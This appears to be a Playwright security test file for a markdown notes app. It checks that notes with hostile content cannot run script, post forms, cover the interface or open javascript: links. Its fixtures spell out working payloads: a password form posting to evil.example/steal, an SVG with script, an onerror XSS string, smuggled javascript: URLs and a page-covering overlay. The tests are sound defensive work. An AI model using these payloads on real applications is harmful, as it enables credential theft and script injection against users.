// Notes, files and links written to attack the app, in Chromium (the security review of 2026-12-21): nothing a note
// holds runs as the app, posts a form, covers the app or opens a script link, an SVG never runs in the app's origin,
// the page's CSP stops inline handlers that would slip past the sanitizer, and the dev proxy serves only the app.
import { expect, test, type Page } from '@playwright/test';

interface Globals {
    harness: { start(files: Record<string, string>): Promise<unknown> };
    pwn?: unknown;
    moment?: unknown;
    app: {
        workspace: {
            openLinkText(path: string, source: string, newLeaf?: boolean | string): Promise<void>;
            activeLeaf: { view: { setMode(mode: string): Promise<void>; cmView: { coordsAtPos(pos: number): { left: number; top: number; bottom: number } | null } } };
        };
        vault: { adapter: { getResourcePath(path: string): string } };
    };
}

const SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>window.pwn = "svg"</script><rect width="10" height="10" fill="red"/></svg>';

const FILES: Record<string, string> = {
    'Forms.md':
        '<form action="https://evil.example/steal"><input type="password" name="p"><button>Sign in</button><textarea></textarea><select></select></form>\n\n' +
        '<div id="moment" style="position:fixed;inset:0;z-index:9999;background:red">cover</div>\n',
    'Callout.md': '> [!note] Title\n> **bold** <img src="x" title="a<br>b<img src=x onerror=window.pwn=1>">\n',
    'Image.md': '![[pic.svg]]\n',
    'pic.svg': SVG,
    'pic.png': 'not really a png',
    'page.html': '<script>window.pwn = "html"</script>',
    'Links.md': '[a](javascript:window.pwn="md") and javascript://x%0awindow.pwn="bare"\n',
};

const pwned = (page: Page) => page.evaluate(() => (window as unknown as Globals).pwn ?? null);

/** Opens the harness with FILES and `name` in reading view. */
async function open(page: Page, name: string, mode = 'preview'): Promise<void> {
    await page.goto('/?harness');
    await page.waitForFunction(() => 'harness' in window);
    await page.evaluate(
        async ([files, note, m]) => {
            const w = window as unknown as Globals;
            await w.harness.start(files);
            await w.app.workspace.openLinkText(note, '');
            await w.app.workspace.activeLeaf.view.setMode(m);
        },
        [FILES, name, mode] as const,
    );
}

test('a note’s forms are removed, its ids cannot replace globals, and its fixed elements stay in its pane', async ({ page }) => {
    await open(page, 'Forms');
    const view = page.locator('.mod-root .markdown-preview-view:visible');
    await expect(view.getByText('cover')).toBeVisible();
    await expect(view.locator('form, input, button, select, textarea')).toHaveCount(0);
    await expect(view.locator('#user-content-moment')).toHaveCount(1);
    expect(await page.evaluate(() => typeof (window as unknown as Globals).moment)).toBe('function');
    const pane = await view.boundingBox();
    const cover = await view.getByText('cover').boundingBox();
    if (!pane || !cover) throw new Error('no boxes');
    expect(cover.x).toBeGreaterThanOrEqual(pane.x - 1);
    expect(cover.x + cover.width).toBeLessThanOrEqual(pane.x + pane.width + 1);
    // The tab bar and the page's own header bar above the note stay on top.
    for (const outside of ['.mod-root .workspace-tab-header-container', 'header.bar']) {
        const onTop = await page.locator(outside).evaluate((el, sel) => {
            const r = el.getBoundingClientRect();
            return document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2)?.closest(sel) === el;
        }, outside);
        expect(onTop, outside).toBe(true);
    }
});

test('a callout keeps its sanitized body without parsing it again', async ({ page }) => {
    await open(page, 'Callout');
    const content = page.locator('.mod-root .callout-content:visible');
    await expect(content.locator('strong')).toHaveText('bold');
    await expect(content.locator('img')).toHaveCount(1);
    await expect(content.locator('img')).toHaveAttribute('title', 'a<br>b<img src=x onerror=window.pwn=1>');
    expect(await pwned(page)).toBeNull();
});

test('an SVG embed shows, from a data: URL whose page has no origin of the app; other files are typed by extension', async ({ page, context }) => {
    await open(page, 'Image');
    const img = page.locator('.mod-root .internal-embed img:visible');
    await expect.poll(() => img.evaluate((el: HTMLImageElement) => el.naturalWidth)).toBe(10);
    const src = await img.getAttribute('src');
    expect(src?.startsWith('data:image/svg+xml')).toBe(true);
    expect(await pwned(page)).toBeNull();
    const svgPage = await context.newPage();
    await svgPage.goto(src ?? '');
    expect(await svgPage.evaluate(() => self.origin)).toBe('null');
    const type = (path: string) => page.evaluate(async p => (await fetch((window as unknown as Globals).app.vault.adapter.getResourcePath(p))).headers.get('content-type'), path);
    expect(await type('pic.png')).toBe('image/png');
    expect(await type('page.html')).toBe('application/octet-stream');
});

test('Mod+click in the editor opens no javascript: link', async ({ page, context }) => {
    await open(page, 'Links', 'source');
    const text = FILES['Links.md'] ?? '';
    for (const at of [text.indexOf('[a]') + 1, text.indexOf('javascript://') + 3]) {
        const box = await page.evaluate(n => (window as unknown as Globals).app.workspace.activeLeaf.view.cmView.coordsAtPos(n), at);
        if (!box) throw new Error('no coordinates');
        await page.keyboard.down('Control');
        await page.mouse.click(box.left + 2, (box.top + box.bottom) / 2);
        await page.keyboard.up('Control');
    }
    await page.waitForTimeout(300);
    expect(context.pages()).toHaveLength(1);
    expect(await pwned(page)).toBeNull();
});

test('the page’s CSP stops inline handlers and form posts that get past the sanitizer', async ({ page }) => {
    await open(page, 'Callout');
    const blocked = await page.evaluate(
        () =>
            new Promise<string[]>(resolve => {
                const seen: string[] = [];
                document.addEventListener('securitypolicyviolation', e => {
                    seen.push(e.effectiveDirective);
                    if (seen.length === 2) resolve(seen);
                });
                document.body.insertAdjacentHTML('beforeend', '<img src="data:," onerror="window.pwn=1">');
                const form = document.body.appendChild(document.createElement('form'));
                form.action = 'https://evil.example/steal';
                form.submit();
            }),
    );
    expect(new Set(blocked)).toEqual(new Set(['form-action', 'script-src-attr']));
    expect(await pwned(page)).toBeNull();
});

test('the dev proxy answers only the app’s own https requests, sandboxed', async ({ request }) => {
    const plain = await request.get('/proxy?url=https://example.com/');
    expect(plain.status()).toBe(400);
    expect(plain.headers()['content-security-policy']).toBe('sandbox');
    expect(plain.headers()['x-content-type-options']).toBe('nosniff');
    const http = await request.get('/proxy?url=http://example.com/', { headers: { 'x-vault-proxy': '1' } });
    expect(http.status()).toBe(400);
});
